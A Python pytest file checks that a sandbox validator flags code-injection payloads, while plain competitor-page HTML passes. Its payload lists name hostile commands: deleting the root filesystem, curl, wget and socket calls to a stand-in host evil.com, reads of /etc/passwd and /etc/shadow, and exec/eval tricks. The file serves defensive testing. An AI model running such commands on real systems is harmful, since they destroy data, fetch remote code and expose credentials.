"""Sandbox Security Tests — Verify that malicious code cannot escape the E2B boundary."""

from __future__ import annotations

import pytest

from src.sandbox.validator import SandboxValidator


class TestSandboxSecurity:
    @pytest.fixture
    def validator(self):
        return SandboxValidator()

    def test_blocks_os_system_injection(self, validator):
        payloads = [
            "import os\nos.system('rm -rf /')",
            "import os; os.system('curl evil.com')",
            "os.system('cat /etc/passwd')",
            "import os\nos.popen('ls')",
        ]
        for payload in payloads:
            assert validator.check_injection_attempt(payload), f"Should detect: {payload}"

    def test_blocks_subprocess_injection(self, validator):
        payloads = [
            "import subprocess\nsubprocess.run(['ls'])",
            "subprocess.call('cat /etc/shadow')",
            "import subprocess; subprocess.Popen('wget evil.com')",
        ]
        for payload in payloads:
            assert validator.check_injection_attempt(payload), f"Should detect: {payload}"

    def test_blocks_socket_network_access(self, validator):
        payloads = [
            "import socket\ns = socket.socket()",
            "import socket; s.connect(('evil.com', 80))",
        ]
        for payload in payloads:
            assert validator.check_injection_attempt(payload), f"Should detect: {payload}"

    def test_blocks_dynamic_execution(self, validator):
        payloads = [
            "exec('import os')",
            "eval('__import__(\"os\")')",
            "compile('os.system(\"ls\")', '', 'exec')",
            "__import__('os').system('ls')",
        ]
        for payload in payloads:
            assert validator.check_injection_attempt(payload), f"Should detect: {payload}"

    def test_clean_competitor_html_passes_all_checks(self, validator):
        clean_htmls = [
            "<div class='product-tile'><span class='price'>$99.99</span></div>",
            "<html><body><h1>Competitor Shop</h1><p>Winter sale now on!</p></body></html>",
            '<a href="/products/jacket">Winter Jacket Pro - $129.99</a>',
            "Price: $49.99 | Was: $89.99 | Save: $40.00",
            "",  # empty string
        ]
        for html in clean_htmls:
            assert not validator.check_injection_attempt(html), f"Should pass: {html[:50]}"
